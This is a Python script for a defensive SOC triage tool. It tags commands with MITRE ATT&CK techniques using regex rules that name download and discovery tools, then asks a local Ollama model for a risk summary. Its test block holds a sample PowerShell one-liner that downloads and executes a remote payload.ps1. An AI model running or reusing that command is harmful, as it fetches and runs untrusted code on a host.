import json
import re
import urllib.error
import urllib.request
from typing import Dict, List


OLLAMA_URL = "http://localhost:11434/api/generate"
MODEL_NAME = "qwen2.5-coder:3b"

MITRE_RULES = [
    (
        r"(?i)\b(?:powershell|pwsh)\b.*(?:-enc|-encodedcommand|-e\b|-en\b)",
        "T1059.001 - Command and Scripting Interpreter: PowerShell (Encoded Command)",
    ),
    (
        r"(?i)\b(?:iex|invoke-expression|downloadstring|downloadfile|invoke-webrequest|iwr|curl|wget|certutil|bitsadmin)\b",
        "T1105 - Ingress Tool Transfer",
    ),
    (
        r"(?i)\b(?:net\s+user|whoami|nltest|dsquery|get-aduser|get-localuser)\b",
        "T1087 - Account Discovery",
    ),
]


def match_mitre_techniques(command_text: str) -> List[str]:
    """Возвращает проверенные техники MITRE ATT&CK по шаблонам команды."""
    matched: List[str] = []
    for pattern, technique in MITRE_RULES:
        if re.search(pattern, command_text) and technique not in matched:
            matched.append(technique)
    return matched


def analyze_command(decoded_cmd: str, iocs: Dict[str, list], timeout: int = 120) -> str:
    """Отправляет расшифрованную команду, IOC и справочник MITRE в локальную модель Ollama."""
    known_mitre = match_mitre_techniques(decoded_cmd)
    mitre_hint = ", ".join(known_mitre) if known_mitre else "None matched locally"

    prompt = (
        "You are a concise Blue Team / SOC L1 triage assistant. "
        "Analyze this decoded command and extracted IOCs. "
        "Use the verified MITRE hint if relevant; do not invent false MITRE names. "
        "Reply in Russian, strictly structured with 4 short lines:\n"
        "1. Risk (Low/Medium/High/Critical)\n"
        "2. Behavior (what it executes/downloads)\n"
        "3. MITRE ATT&CK (use verified hint or state None)\n"
        "4. Next step (concrete check for analyst)\n\n"
        f"Verified MITRE hint: {mitre_hint}\n"
        f"Decoded command: {decoded_cmd}\n"
        f"IOCs: {json.dumps(iocs)}"
    )

    payload = {
        "model": MODEL_NAME,
        "prompt": prompt,
        "stream": False,
        "options": {
            "temperature": 0.1,
        },
    }

    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    req = urllib.request.Request(
        OLLAMA_URL,
        data=json.dumps(payload).encode("utf-8"),
        headers={"Content-Type": "application/json"},
        method="POST",
    )

    try:
        with opener.open(req, timeout=timeout) as resp:
            body = json.loads(resp.read().decode("utf-8"))
            return body.get("response", "").strip()
    except (urllib.error.URLError, TimeoutError) as exc:
        return (
            f"[Ollama error: {exc}. "
            "Check 'ollama list' and ensure model is loaded.]"
        )


if __name__ == "__main__":
    sample_cmd = "IEX (New-Object Net.WebClient).DownloadString('http://192.168.1.50/payload.ps1')"
    sample_iocs = {"ips": ["192.168.1.50"], "urls": ["http://192.168.1.50/payload.ps1"]}
    print(analyze_command(sample_cmd, sample_iocs))
